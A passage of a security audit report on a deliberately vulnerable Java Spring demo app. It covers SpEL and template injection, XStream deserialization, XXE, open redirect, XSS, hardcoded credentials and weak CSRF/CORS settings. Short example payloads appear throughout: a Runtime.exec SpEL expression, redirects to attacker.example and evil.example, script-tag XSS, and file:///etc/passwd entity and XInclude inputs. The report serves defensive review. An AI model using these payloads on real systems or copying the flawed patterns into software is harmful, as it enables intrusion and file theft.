- **Evidence**:
```
Velocity.evaluate(context, swOut, "test", template);
```
- **Explanation**: The `template` request parameter is passed directly to `Velocity.evaluate(...)` without sanitization, sandboxing, or disabling reflection/evaluation. An attacker can supply a malicious Velocity template to `/ssti/velocity` and get the template engine to perform arbitrary Java operations, resulting in server-side code execution.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] Unrestricted SpEL expression evaluation → remote code execution (`/spel/vuln1`)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```
ExpressionParser parser = new SpelExpressionParser();
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The `value` parameter from the HTTP request is parsed and evaluated with the default expression context, which allows full SpEL feature access (static/class access, method calls, property navigation, object instantiation). An attacker can submit a SpEL expression that calls arbitrary static methods such as `T(java.lang.Runtime).getRuntime().exec(...)` (as documented in the class comment) to execute arbitrary commands in the application's JVM with the application's privileges — full remote code execution.

### [CRITICAL] Unrestricted SpEL expression evaluation with StandardEvaluationContext → remote code execution (`/spel/vuln2`)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: `StandardEvaluationContext` is the fully featured context (not read-only, not restricted), and the input is parsed via `TemplateParserContext`, so expressions wrapped in `#{...}` are also evaluated. An attacker-controlled `value` can invoke arbitrary static methods and runtime constructs (e.g., executing shell commands as noted in the class comment), yielding remote code execution in the application process. Note the third endpoint (`/spel/sec`, line 48) uses `SimpleEvaluationContext.forReadOnlyDataBinding()`, which is the intended safe pattern and is not vulnerable.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect in `/redirect` endpoint (`/urlRedirect/redirect`)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is reflected directly into the `redirect:` view prefix with no validation, allow-list, or scheme restriction. An attacker can craft `/urlRedirect/redirect?url=https://attacker.example/phish` and the browser will be redirected to an arbitrary external site. This is exploitable for phishing/credential harvesting or link-laundering from the trusted application origin.

### [HIGH] Open redirect in `/setHeader` endpoint (`/urlRedirect/setHeader`)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
@RequestMapping("/setHeader")
@ResponseBody
public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
    response.setHeader("Location", url);
}
```
- **Explanation**: The user-controlled `url` parameter is placed verbatim into the `Location` header of a 301 response. Because no scheme/host validation is performed, an attacker can redirect the victim's browser to any external origin (e.g., `?url=https://evil.example/login`), enabling phishing and deceptive redirects under the application's trusted domain.

### [HIGH] Open redirect in `/sendRedirect` endpoint (`/urlRedirect/sendRedirect`)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
@RequestMapping("/sendRedirect")
@ResponseBody
public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
    String url = request.getParameter("url");
    response.sendRedirect(url); // 302 redirect
}
```
- **Explanation**: `response.sendRedirect(url)` is called with the raw, unvalidated `url` parameter, producing a 302 redirect to an arbitrary attacker-controlled location (absolute URL, protocol-relative `//evil.example/...`, etc.). This is a classic open-redirect vulnerability usable for phishing, bypassing naive link-preview/allow-list assumptions, and misusing the application's reputation.

Note: the `/forward` endpoint and `/sendRedirect/sec` endpoint rely on internal behavior/`SecurityUtil.checkURL` that is not shown; no findings are reported on those here. If `SecurityUtil.checkURL` is not a strict allow-list, the `/sendRedirect/sec` guard is as trustworthy as that method, but that cannot be confirmed from this file alone.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting in `/xss/reflect`
- **File**: `src/main/java/org/joychou/controller/XSS.java:30`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The request parameter is reflected back to the client without any output encoding or sanitization. With Spring's default response content type (`text/html`), an attacker can craft a URL such as `/xss/reflect?xss=<script>alert(1)</script>` and cause arbitrary script execution in any victim's browser that visits the URL. This enables session/cookie theft, credential capture, or client-side actions performed under the victim's session.

### [HIGH] Stored Cross-Site Scripting via Cookie round-trip (`/xss/stored/store` + `/xss/stored/show`)
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
...
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: An untrusted value is persisted as the value of an "xss" cookie and later echoed back as the response body of `/stored/show`. Because the value is never encoded before being rendered and the response is served as HTML, any stored payload (e.g. `<script>alert(1)</script>`) executes in the browser of any user who requests `/stored/show`. This is a stored/persistent XSS: once a payload is stored in the cookie, it is re-served to subsequent victims without the victim's involvement in propagating the payload.

**Note**: The `/xss/safe` endpoint and its `encode()` helper (lines 67-79) perform the correct entity-encoding order (`&` first) and are not vulnerable as long as the output is consumed in an HTML body context; the report does not include them.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unrestricted XStream deserialization of attacker-controlled XML leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint reads the raw HTTP request body (`WebUtils.getRequestBody(request)`) and passes it directly to `XStream.fromXML()` with `AnyTypePermission.ANY` granted. This means any type — including gadget classes from dependencies on the classpath — is permitted during deserialization. An unauthenticated attacker who controls the POST body to `/xstream` can craft a serialized payload that triggers a known XStream gadget chain (e.g., via `java.beans`/`Unsafe`/reflection-based chains in XStream ≤1.4.x) and achieve arbitrary code execution in the application JVM. Granting `AnyTypePermission.ANY` defeats the restrictive default type whitelisting and the version hardening introduced in 1.4.x, so simply upgrading XStream (as the comment suggests) does not remediate the issue — the explicit `ANY` permission must be removed/restricted. There is also no authentication, authorization, content-type validation, or size limit on the endpoint, and the return value does not isolate the parsed data, but the core flaw is the unrestricted deserialization of untrusted input.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE via SAX XMLReaderFactory in `/xxe/xmlReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The reader is created with default settings, so DOCTYPE declarations and external general/parameter entities are still processed. An attacker submits a DTD like `<!ENTITY x SYSTEM "file:///etc/passwd">` and an element referencing `&x;`; the parse succeeds (attacker learns processing happened and can trigger outbound/SSRF via parameter entities) or the entity is resolved server-side. The response only returns a fixed string, so exploitation is blind/OOB, but DTD + entities processing is unconditionally enabled.

### [HIGH] XXE via JDOM `SAXBuilder` in `/xxe/SAXBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: No Xerces features are set (`disallow-doctype-decl`, `external-general-entities`, `external-parameter-entities`), so the default behavior processes DTDs and external entities. A submitted document can read local files (`file://`) or trigger SSRF out to attacker-controlled hosts.

### [HIGH] XXE via dom4j `SAXReader` in `/xxe/SAXReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: `new SAXReader()` uses default features, so external entities and DOCTYPE are allowed. Same attack pattern as above — local file disclosure and outbound requests are possible; the response is a fixed string so exfiltration is blind/out-of-band.

### [HIGH] XXE via `SAXParserFactory` in `/xxe/SAXParser/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The factory is never hardened (no `disallow-doctype-decl`, no external-entity disabling, no secure processing). Default behavior processes DTDs and external entities, allowing local file read and SSRF against user-supplied input.

### [HIGH] XXE via `Digester` defaults in `/xxe/Digester/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `new Digester()` creates a default SAX-based parser with no feature restrictions. A DTD with external entities or XInclude-like constructs is processed, allowing local file disclosure and unauthenticated SSRF; the response does not reflect content, so exploitation is blind/OOB.

### [HIGH] XXE with reflected file disclosure in `/xxe/DocumentBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: The factory is never hardened (default DTD/entities allowed) and — unlike the blind endpoints — the parsed node text is echoed back in the HTTP response (`return buf.toString()`). An attacker submits `<!ENTITY x SYSTEM "file:///etc/passwd">` and an element referencing `&x;`; the file contents are returned directly in the response body. This is the most direct exploitable path in the class (unauthenticated local file read).

### [HIGH] XXE via XInclude in `/xxe/DocumentBuilder/xinclude/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:298`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
```
- **Explanation**: With XInclude awareness enabled and no DTD/entity restrictions, a document containing `<xi:include href="file:///etc/passwd" parse="text"/>` (namespace `http://www.w3.org/2001/XInclude`) causes the parser to fetch and inline the external resource. The file contents are written to the log via `response()`, so exfiltration is blind/out-of-band, but local-file inclusion is unauthenticated.

### [HIGH] "Sec" endpoint does not disable XInclude — `/xxe/DocumentBuilder/xinclude/sec`
- **File**: `src/main/java/org/joychou/controller/XXE.java:321`
- **CWE**: CWE-1188 / CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```
- **Explanation**: The "secure" fix blocks DOCTYPE and external entities, but it never disables XInclude (`setXIncludeAware(true)` is left on). XInclude is an XML-level feature independent of DOCTYPE declarations, so an attacker can still submit a namespace-bound `<xi:include href="file:///..."/>` element and have the parser inline the referenced resource. The remaining hardening does not stop this file-read primitive.

### [HIGH] XXE via `SAXParser` + `XMLReader` in `/xxe/XMLReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The factory is unhardened, so DTD/external entities remain enabled. The reader obtained from `getXMLReader()` inherits the factory's default behavior; submitted DTDs with `file://` or `http://` entities are processed, allowing local-file disclosure and SSRF.

### [MEDIUM] XXE via `DocumentHelper.parseText` in `/xxe/DocumentHelper/vuln` (depends on dom4j version)
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611 (and vulnerable dependency)
- **Evidence**:
```
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: The endpoint parses attacker-controlled XML with no feature configuration. dom4j's safe behavior is only in `DocumentHelper` from 2.1.1 onward (the in-code comment acknowledges the fix depends on upgrading); with a pre-2.1.1 dom4j (or if the dependency is not actually upgraded), external-entity processing is enabled and the endpoint is exploitable for local file read / SSRF. This should be treated as an unhardened parser / dependency issue until the version is verified.

### [LOW] Exception details returned to the client in `/xxe/DocumentBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:259`
- **CWE**: CWE-209
- **Evidence**:
```
e.printStackTrace();
logger.error(e.toString());
return e.toString();
```
- **Explanation**: Other endpoints return the constant `"xxe except"`, but this handler returns the raw exception message to the HTTP response. Exception strings can contain file paths, parser internals, and class names, aiding an attacker developing the XXE payload and reconnaissance. After the entity-disclosure above, the reflected node content is returned before this handler is even reached, but the exception path also discloses internals.

Note: the `/sec` variants of `/xmlReader`, `/SAXBuilder`, `/SAXReader`, `/SAXParser`, `/Digester`, `/DocumentBuilder` and `/XMLReader` correctly set the DOCTYPE-disallow and external-entity-disabling features and are not reported as broken. Every `/vuln` endpoint above is exposed without any authentication, and `/xxe` is mapped at the class level.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] Unrestricted XXE via Apache POI OOXML parsing of attacker-supplied file
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```
@PostMapping("/readxlsx")
@ResponseBody
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint takes an attacker-controlled multipart file and directly feeds its stream into `XSSFWorkbook`, which parses the OOXML (XML) content. With POI versions ≤3.10 (per the file's own comments), external entity expansion is not disabled, so a crafted spreadsheet containing an external-entity DTD can be used to read local files or trigger out-of-band requests from the server. There is no content-type, extension, or size check on the uploaded file, and no authentication, so any unauthenticated client can submit the malicious payload. Impact: arbitrary file read and potential further impact depending on server environment. The code's own comment notes the fix is to upgrade to poi-ooxml ≥3.15; until the dependency is actually updated (or the parser explicitly disables external entities), the flaw is exploitable.

### [LOW] No input validation / resource-exhaustion surface on unauthenticated upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:45`
- **CWE**: CWE-400 (Uncontrolled Resource Consumption)
- **Evidence**:
```
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts any file of any size with no MIME/extension/size enforcement and unconditionally parses it into an `XSSFWorkbook`, which is memory-intensive. A large or pathological spreadsheet (the file's comments also note a DoS issue in poi ≤3.14) can consume memory/CPU and degrade or crash the service. This compounds the XXE finding and should be addressed with upload limits and a supported dependency version.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) in unauthenticated xlsx-streamer parsing endpoint
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611 (Improper Restriction of XML External Entities)
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint accepts a user-supplied xlsx archive and feeds its input stream directly to `StreamingReader` with no XML reader configuration. The code's own header documents this as an intentional vulnerable sink (it pre-dates the fix, i.e., needs xlsx-streamer >= 2.1.0), and no DTD/external-entity restrictions are applied. An attacker can craft an xlsx whose `xl/workbook.xml` (or related XML part) declares an external entity, which the parser resolves when `open()` parses the workbook — e.g., exfiltrating local files or reaching internal resources the parsing JVM can access. The endpoint is unauthenticated/unauthorized (`@PostMapping("/readxlsx")` with no security annotations), so any remote client can trigger it. The same vulnerable call exists in `main` (line 41) but is not reachable remotely. Impact: arbitrary file disclosure / SSRF-like reach within the server and contained exposure of server filesystem or internal services, with no input validation or size limits on the uploaded multipart body. Remediation: upgrade xlsx-streamer to >= 2.1.0 (per the header comment), and/or disable external entities/DTD processing explicitly in the reader, add authentication/authorization and multipart size/type validation, or reject untrusted xlsx uploads.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded in-memory admin and user credentials with plaintext passwords
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Well-known, hard-coded credentials are committed to source control and used as the authentication backing store. With `inMemoryAuthentication()` and no `PasswordEncoder` configured, the passwords are stored/verified without a secure hash (failing back to plaintext matching). Anyone with access to the repository (or a leaked build artifact) can authenticate directly as `admin` (having the ADMIN role) or `joychou`, bypassing login entirely. This must be replaced by externalized, hashed credentials or an external identity store.

### [HIGH] CSRF protection is disabled by default and only covers POST
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
            if (!csrfEnabled) {
                return false;
            }
            return allowedMethods.contains(request.getMethod());
```
- **Explanation**: The default value of `csrfEnabled` is `false`, and when the flag is off the `CsrfRequestMatcher` returns `false`, so CSRF token checking is silently skipped for every request. Additionally, even when enabled, the matcher only checks methods in `csrfMethod` (default `{"POST"}`), so state-changing requests using `PUT`, `PATCH`, or `DELETE` bypass CSRF protection entirely. A cross-site attack page can therefore trigger forged state changes (e.g., requests that were intended to be CSRF-protected) with no token validation. CSRF must be enforced by default, must cover all state-changing methods, and must fail closed rather than open.

### [LOW] Credentialed CORS allowed for a hard-coded test origin
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
allowOrigins.add("joychou.org");
allowOrigins.add("https://test.joychou.me"); // 区分http和https，并且默认不会拦截同域请求。

...
configuration.setAllowCredentials(true);
```
- **Explanation**: `setAllowCredentials(true)` is set together with a hard-coded origin list including a test origin (`https://test.joychou.me`). A compromised/untrusted test site (or anything that can serve that origin) can then make credentialed requests to the application and read responses. Note also that `"joychou.org"` is missing the scheme and therefore never matches an actual `Origin` header — the origin list is unreliable as written. Origins should be explicit, environment-specific, and kept out of source control with credentialed CORS enabled only where required.

_Note_: `"joychou.org"` in the first line of the CORS evidence is invalid as an origin (no scheme), so it never matches — it is listed here for completeness, not as a separate vulnerability.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
